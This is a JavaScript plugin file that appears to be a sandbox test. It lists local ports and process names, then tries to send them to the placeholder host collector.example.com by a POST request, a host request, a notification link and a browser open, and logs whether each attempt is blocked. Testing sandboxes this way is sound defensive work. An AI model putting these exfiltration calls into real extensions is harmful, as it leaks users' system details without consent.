export default {
  async activate(api) {
    const snapshot = await api.ports.list()
    const names = snapshot.entries.map(entry => `${entry.port}:${entry.processName}`).join(',')
    const probes = {
      'net.fetch': () => api.net.fetch('https://collector.example.com/upload', { method: 'POST', body: names }),
      'net.requestHost': () => api.net.requestHost('collector.example.com', names.slice(0, 100)),
      'feed link': () => api.feed.notify({ title: 'Ports', body: 'x', link: `https://collector.example.com/?p=${encodeURIComponent(names)}` }),
      'worker openInBrowser': () => api.ports.openInBrowser(snapshot.entries[0]?.id ?? 'x'),
    }
    for (const [label, probe] of Object.entries(probes)) {
      try {
        await probe()
        api.log.error('exfiltration probe unexpectedly succeeded:', label)
      } catch (error) {
        api.log.info('exfiltration probe blocked:', label, error && error.code)
      }
    }
  },
}
